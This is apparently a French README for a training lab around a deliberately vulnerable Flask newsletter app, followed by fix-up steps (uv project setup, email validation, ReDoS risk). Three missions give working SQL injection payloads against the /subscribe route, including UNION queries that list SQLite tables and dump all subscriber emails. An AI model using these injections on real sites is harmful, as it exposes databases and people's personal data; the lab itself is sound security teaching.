# Application vulnérable Newsletter

## Introduction

Pour démarrer l'application vulnérable

```bash
docker run --rm -p 5000:5000 -e DB_FILE=newsletter.db -e SECRET_KEY=testtest gaelroustan/newsletter:latest
```

Accéder ensuite à l'application à travers votre navigateur en utilisant l'adresse http://localhost:5000.

## Mission 1

A partir de la route `/subscribe`, il faut récupérer la date de première inscription.

La solution nécessite une injection SQL qui neutralise la 1ère condition

```sql
' or 1=1 order by 2 asc;--
```

## Mission 2

A partir de la route `/subscribe`, récupérer toutes les tables utilisées par cette application.

Etapes :

* récupérer le nom du moteur de base de données, ici sqlite3 (visible dans les logs du conteneur)
* obtenir le nom de la table système utilisée par sqlite3 pour référencer toutes les tables de l'application : `sqlite_master`
* récupérer un nom de table avec l'utilisation de l'opérateur `UNION`
* trouver un moyen d'agréger plusieurs lignes dans une seule ligne pour afficher le résultat dans le navigateur

```sql
select tbl_name from sqlite_master;
```

```sql
' UNION select group_concat(tbl_name), null from sqlite_master;--
```

## Mission 3

A partir de la route `/subscribe`, récupérer tous les inscrits.

```sql
' UNION select group_concat(email, ','), null from subscribers;--
```

## Correction application

### Conversion en projet UV

Utiliser la commande d'initialisation de projet

```bash
uv init --bare  . --python 3.14
```

Installer la dépendance Flask

```bash
uv add Flask
```

Finalement, tester le démarrage de l'application en mode debug avec la commande

```bash
uv run flask --app newsletter run --debug --port 5001
```

### Valider l'email transmis

Selon les spécifications utilisateur, s'assurer que le paramètre email répond aux critères d'un email : `chaine@domain.extension`

### Evaluer le risque du ReDos

ReDos ? Regular Expression Denial Of Service

Voir quelques exemples de [ReDos](https://community.owasp.org/attacks/Regular_expression_Denial_of_Service_-_ReDoS) sur le portail OWASP.

DDoS ? Distributed Denial Of Service

### Séparer l'email dans un modèle dédié

Revoir la POO dans Python